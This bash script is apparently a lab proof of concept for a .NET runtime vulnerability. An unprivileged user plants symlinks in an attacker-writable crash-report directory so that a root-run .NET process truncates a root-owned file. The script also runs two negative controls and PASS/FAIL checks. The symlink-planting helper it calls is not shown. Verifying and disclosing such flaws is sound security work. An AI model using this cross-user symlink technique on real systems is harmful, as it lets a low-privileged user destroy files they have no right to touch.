#!/usr/bin/env bash
# E21 Q26 cross-UID startup-probe proof on official mcr.microsoft.com/dotnet/sdk:11.0.101.
# Inert local lab inside a disposable container on an Aeora public GitHub-hosted runner.
# No external target, credential, customer data or production system is used.
set -euxo pipefail

OUT=/lab/out/ubuntu
mkdir -p "$OUT"
exec > >(tee "$OUT/run.log") 2>&1

echo "== host =="
uname -a
cat /etc/os-release
id

echo "== dotnet =="
/usr/share/dotnet/dotnet --info | tee "$OUT/dotnet-info.txt"
RUNTIME=/usr/share/dotnet/shared/Microsoft.NETCore.App/11.0.1
sha256sum "$RUNTIME/libcoreclr.so" | tee "$OUT/libcoreclr.sha256"
sha256sum /lab/app/CrashProbe.dll /lab/app/CrashProbe.runtimeconfig.json | tee "$OUT/app.sha256"

echo "== kernel symlink gates =="
for f in /proc/sys/fs/protected_symlinks /proc/sys/fs/protected_regular /proc/sys/fs/protected_hardlinks /proc/sys/kernel/ns_last_pid /proc/sys/kernel/pid_max; do
  printf '%s=' "$f"
  cat "$f"
done | tee "$OUT/kernel-gates.txt"

echo "== PAM files (context only) =="
for f in /etc/pam.d/su /etc/pam.d/common-auth; do
  if [ -f "$f" ]; then
    echo "=== $f ==="
    cat "$f"
  else
    echo "=== $f absent ==="
  fi
done | tee "$OUT/pam-context.txt"

if ! command -v python3 >/dev/null 2>&1; then
  apt-get update -qq
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq python3-minimal >/dev/null
fi
if ! command -v runuser >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq util-linux >/dev/null
fi
if ! command -v useradd >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq passwd >/dev/null
fi

id e21attacker >/dev/null 2>&1 || useradd -m -u 1001 -s /bin/bash e21attacker
id e21attacker

fail=0
pass() { echo "PASS $*"; }
fails() { echo "FAIL $*"; fail=1; }

make_sentinel() {
  local f="$1"
  dd if=/dev/zero of="$f" bs=1 count=40 status=none
  chmod 600 "$f"
  chown root:root "$f"
}

mode_size_inode() {
  stat -Lc 'inode=%i size=%s mode=%a owner=%u:%g' "$1"
}

count_probe_links() {
  find "$1" -maxdepth 1 -name '.probe-*' -type l 2>/dev/null | wc -l | tr -d ' '
}

run_root_victim() {
  local label="$1" rootdir="$2" enable="$3" log="$4"
  DOTNET_EnableCrashReport="$enable" \
  DOTNET_DbgEnableMiniDump=0 \
  DOTNET_CrashReportRootPath="$rootdir" \
  /usr/share/dotnet/dotnet /lab/app/CrashProbe.dll >"$log" 2>&1 &
  local child=$!
  local i
  for i in $(seq 1 100); do
    if grep -q 'CrashProbe pid=' "$log" 2>/dev/null; then break; fi
    sleep 0.05
  done
  LAST_VPID="$(sed -n 's/^CrashProbe pid=\([0-9][0-9]*\)$/\1/p' "$log" | head -1)"
  if [ -n "$LAST_VPID" ] && [ -r "/proc/$LAST_VPID/status" ]; then
    grep '^Uid:' "/proc/$LAST_VPID/status" | tee "$OUT/${label}.proc-uid.txt" || true
  fi
  wait "$child" || true
  grep 'CrashProbe pid=' "$log" || true
  echo "VICTIM_LABEL=$label VICTIM_PID=${LAST_VPID:-unknown}"
}

echo "== setup: direct attacker truncation must fail =="
make_sentinel /root/e21-sentinel-direct
mode_size_inode /root/e21-sentinel-direct | tee "$OUT/direct-before.txt"
set +e
runuser -u e21attacker -- bash -c 'printf Z > /root/e21-sentinel-direct' >"$OUT/direct-attempt.txt" 2>&1
direct_rc=$?
set -e
echo "direct_truncate_rc=$direct_rc" | tee "$OUT/direct-attempt.rc"
mode_size_inode /root/e21-sentinel-direct | tee "$OUT/direct-after.txt"
if [ "$direct_rc" -ne 0 ]; then pass "direct attacker truncate denied"; else fails "direct attacker truncate unexpectedly succeeded"; fi

echo "== Attack A: attacker-owned report tree, root victim, EnableCrashReport=1 =="
make_sentinel /root/e21-sentinel-a
mode_size_inode /root/e21-sentinel-a | tee "$OUT/a-before.txt"
rm -rf /tmp/e21crash-a
install -d -o e21attacker -g e21attacker -m 0755 /tmp/e21crash-a
runuser -u e21attacker -- mkdir -p /tmp/e21crash-a/.dotnet/crash-reports
runuser -u e21attacker -- bash -c 'stat -c "%n %a %U:%G" /tmp/e21crash-a /tmp/e21crash-a/.dotnet /tmp/e21crash-a/.dotnet/crash-reports' | tee "$OUT/a-tree-owner.txt"
fallback_a="$(cat /proc/sys/kernel/ns_last_pid)"
runuser -u e21attacker -- python3 /lab/plant_probes.py /root/e21-sentinel-a /tmp/e21crash-a/.dotnet/crash-reports 20000 "$fallback_a" | tee "$OUT/a-plant.txt"
links_before_a="$(count_probe_links /tmp/e21crash-a/.dotnet/crash-reports)"
echo "probe_links_before_a=$links_before_a" | tee "$OUT/a-links-before.txt"
run_root_victim a /tmp/e21crash-a 1 "$OUT/a-victim.log"
vpid_a="$LAST_VPID"
links_after_a="$(count_probe_links /tmp/e21crash-a/.dotnet/crash-reports)"
echo "probe_links_after_a=$links_after_a" | tee "$OUT/a-links-after.txt"
if grep -q '^Uid:[[:space:]]*0[[:space:]]' "$OUT/a.proc-uid.txt" 2>/dev/null; then pass "root victim process runs as UID 0"; else fails "victim process is not UID 0"; fi
mode_size_inode /root/e21-sentinel-a | tee "$OUT/a-after.txt"
a_size="$(stat -Lc %s /root/e21-sentinel-a)"
a_ino_before="$(sed -n 's/.*inode=\([0-9][0-9]*\).*/\1/p' "$OUT/a-before.txt")"
a_ino_after="$(stat -Lc %i /root/e21-sentinel-a)"
if [ "$a_size" = "0" ] && [ "$a_ino_before" = "$a_ino_after" ]; then pass "root sentinel truncated in place (size 0, inode preserved)"; else fails "root sentinel not truncated in place"; fi
if [ -n "$vpid_a" ] && [ -L "/tmp/e21crash-a/.dotnet/crash-reports/.probe-$vpid_a" ]; then fails "victim probe symlink still present"; else pass "victim probe symlink consumed"; fi
if [ "$links_after_a" = "$((links_before_a - 1))" ]; then pass "exactly one planted probe symlink consumed"; else fails "probe symlink count delta unexpected ($links_before_a -> $links_after_a)"; fi

echo "== Control B: same root victim, attacker-owned root, no planted probe symlink =="
make_sentinel /root/e21-sentinel-b
mode_size_inode /root/e21-sentinel-b | tee "$OUT/b-before.txt"
rm -rf /tmp/e21crash-b
install -d -o e21attacker -g e21attacker -m 0755 /tmp/e21crash-b
runuser -u e21attacker -- mkdir -p /tmp/e21crash-b/.dotnet/crash-reports
run_root_victim b /tmp/e21crash-b 1 "$OUT/b-victim.log"
mode_size_inode /root/e21-sentinel-b | tee "$OUT/b-after.txt"
b_size="$(stat -Lc %s /root/e21-sentinel-b)"
if [ "$b_size" = "40" ]; then pass "negative control without symlink leaves sentinel unchanged"; else fails "negative control without symlink changed sentinel"; fi

echo "== Control C: one-factor gate, EnableCrashReport=0 with identical planted symlinks =="
make_sentinel /root/e21-sentinel-c
mode_size_inode /root/e21-sentinel-c | tee "$OUT/c-before.txt"
rm -rf /tmp/e21crash-c
install -d -o e21attacker -g e21attacker -m 0755 /tmp/e21crash-c
runuser -u e21attacker -- mkdir -p /tmp/e21crash-c/.dotnet/crash-reports
fallback_c="$(cat /proc/sys/kernel/ns_last_pid)"
runuser -u e21attacker -- python3 /lab/plant_probes.py /root/e21-sentinel-c /tmp/e21crash-c/.dotnet/crash-reports 20000 "$fallback_c" | tee "$OUT/c-plant.txt"
run_root_victim c /tmp/e21crash-c 0 "$OUT/c-victim.log"
vpid_c="$LAST_VPID"
mode_size_inode /root/e21-sentinel-c | tee "$OUT/c-after.txt"
c_size="$(stat -Lc %s /root/e21-sentinel-c)"
if [ "$c_size" = "40" ]; then pass "one-factor gate with EnableCrashReport=0 leaves sentinel unchanged"; else fails "gate control changed sentinel"; fi
if [ -n "$vpid_c" ] && [ -L "/tmp/e21crash-c/.dotnet/crash-reports/.probe-$vpid_c" ]; then pass "gate control probe symlink remains"; else fails "gate control unexpectedly consumed probe symlink"; fi

echo "== Summary =="
echo "E21_Q26_UBUNTU_IMAGE=mcr.microsoft.com/dotnet/sdk:11.0.101"
echo "E21_Q26_UBUNTU_RUNTIME=Microsoft.NETCore.App 11.0.1"
echo "E21_Q26_UBUNTU_CRASHREPORTROOTPATH_ATTACKER_WRITABLE=YES"
echo "E21_Q26_UBUNTU_RESULT=$([ "$fail" = 0 ] && echo PASS || echo FAIL)"
exit "$fail"
